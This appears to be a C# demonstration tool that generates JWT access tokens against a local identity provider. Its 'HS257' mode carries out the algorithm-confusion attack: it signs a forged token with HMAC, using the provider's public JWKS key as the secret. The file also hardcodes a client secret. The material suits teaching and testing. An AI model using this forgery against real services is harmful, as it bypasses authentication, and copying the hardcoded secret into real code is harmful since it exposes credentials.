using System.Text;
using System.Text.Json;
using Acme.TokenTool;
using Microsoft.IdentityModel.Tokens;
using Spectre.Console;

var algorithm = args.Length > 0 ? args[0].ToUpperInvariant() : "RS256";
string[] validAlgorithms = ["RS256", "HS256", "HS257"];

if (string.IsNullOrEmpty(algorithm) || !validAlgorithms.Contains(algorithm))
{
    WriteError("Usage: Acme.TokenTool <RS256|HS256|HS257>");
    return;
}

var serializerOptions = new JsonSerializerOptions
{
    PropertyNamingPolicy = JsonNamingPolicy.CamelCase,
    WriteIndented = false
};

string? accessToken = null;
if (algorithm == "RS256")
{
    accessToken = await GetAccessTokenFromIdp();
}
else if (algorithm == "HS256")
{
    accessToken = GenerateSharedSecretAccessToken();
}
else if (algorithm == "HS257")
{
    accessToken = await GenerateUnsafeAccessToken();
}

if (accessToken != null)
{
    AnsiConsole.MarkupLine($"Generated access token signed using the [bold]{algorithm}[/] algorithm:");
    AnsiConsole.WriteLine();
    WriteLine(accessToken);
    AnsiConsole.WriteLine();
}

return;

async Task<string?> GetAccessTokenFromIdp()
{
    using var client = new HttpClient();
    client.BaseAddress = new Uri("https://localhost:5000");
    
    var response = await client.PostAsync("connect/token", new FormUrlEncodedContent(
    [
        new KeyValuePair<string, string>("grant_type", "client_credentials"),
        new KeyValuePair<string, string>("client_id", "m2m.client"),
        new KeyValuePair<string, string>("scope", "api.weather"),
        new KeyValuePair<string, string>("client_secret", "511536EF-F270-4058-80CA-1C89C192F69A")
    ]));
    
    if (!response.IsSuccessStatusCode)
    {
        WriteError($"Failed to get access token: {response.StatusCode}");
        return null;
    }
    
    var content = await response.Content.ReadAsStringAsync();
    var tokenResponse = JsonSerializer.Deserialize<TokenResponse>(content);
    if (string.IsNullOrEmpty(tokenResponse?.AccessToken))
    {
        WriteError("Failed to deserialize access token response.");
        return null;
    }
    
    return tokenResponse.AccessToken;
}

(string header, string payload) GenerateJwtHeaderAndPayload(string kid)
{
    var header = new
    {
        alg = "HS256",
        typ = "at+jwt",
        kid
    };
    
    var payload = new
    {
        iss = "https://localhost:5000", 
        nbf = DateTimeOffset.UtcNow.ToUnixTimeSeconds(),
        iat = DateTimeOffset.UtcNow.ToUnixTimeSeconds(),
        exp = DateTimeOffset.UtcNow.AddHours(1).ToUnixTimeSeconds(),
        aud = "api.weather",
        scope = new[] { "api.weather" },
        client_id = "m2m.client",
        jti = Guid.NewGuid().ToString("N").ToUpperInvariant()
    };
    
    var headerJson = JsonSerializer.Serialize(header, serializerOptions);
    var headerBase64 = ConvertStringToBase64Url(headerJson);
    
    var payloadJson = JsonSerializer.Serialize(payload, serializerOptions);
    var payloadBase64 = ConvertStringToBase64Url(payloadJson);
    
    return (headerBase64, payloadBase64);
}

string GenerateSharedSecretAccessToken()
{
    // Generate a shared secret access token using HS256
    var secret = "511536EF-F270-4058-80CA-1C89C192F69A"u8.ToArray();
    var key = new SymmetricSecurityKey(secret);

    return CreateSignedHs256Token("hs256-1", key);
}

async Task<string?> GenerateUnsafeAccessToken()
{
    // Retrieve the public key from the IdP
    using var client = new HttpClient();
    client.BaseAddress = new Uri("https://localhost:5000");

    var response = await client.GetAsync(".well-known/openid-configuration/jwks");
    if (!response.IsSuccessStatusCode)
    {
        WriteError($"Failed to retrieve public key: {response.StatusCode}");
        return null;
    }
    
    var content = await response.Content.ReadAsStringAsync();
    var keys = JsonSerializer.Deserialize<JwkKeySet>(content);
    if (keys is null || keys.Keys.Count == 0)
    {
        WriteError("Failed to retrieve public key: no key material found.");
        return null;
    }

    var jwk = keys.Keys.First();
    WriteLine($"Using public key with kid {jwk.KeyId} to generate access token...");
    
    // Use the JSON representation of the first key as the secret -- DON'T DO THIS IN PRODUCTION!
    // This is just for demonstration purposes to show how an attacker might misuse the public key.
    var secret = JsonSerializer.Serialize(jwk, serializerOptions); 
    var key = new SymmetricSecurityKey(Encoding.UTF8.GetBytes(secret));
    
    return CreateSignedHs256Token(jwk.KeyId, key);
}

string CreateSignedHs256Token(string kid, SymmetricSecurityKey signingKey)
{
    using var signingAlgorithm = signingKey.CryptoProviderFactory.CreateKeyedHashAlgorithm(signingKey.Key, "HS256");
    
    var (headerBase64, payloadBase64) = GenerateJwtHeaderAndPayload(kid);

    var signature = signingAlgorithm.ComputeHash(Encoding.UTF8.GetBytes($"{headerBase64}.{payloadBase64}"));
    var signatureBase64 = ConvertToBase64Url(signature); 
    
    return $"{headerBase64}.{payloadBase64}.{signatureBase64}";
}

string ConvertStringToBase64Url(string input)
{
    return ConvertToBase64Url(System.Text.Encoding.UTF8.GetBytes(input));
}

string ConvertToBase64Url(byte[] input)
{
    return Convert.ToBase64String(input)
        .TrimEnd('=').Replace('+', '-').Replace('/', '_');
}

void WriteLine(string text)
{
    AnsiConsole.MarkupLine(Markup.Escape(text));
}

void WriteError(string text)
{
    AnsiConsole.MarkupLine("[red]{0}[/]", Markup.Escape(text));
}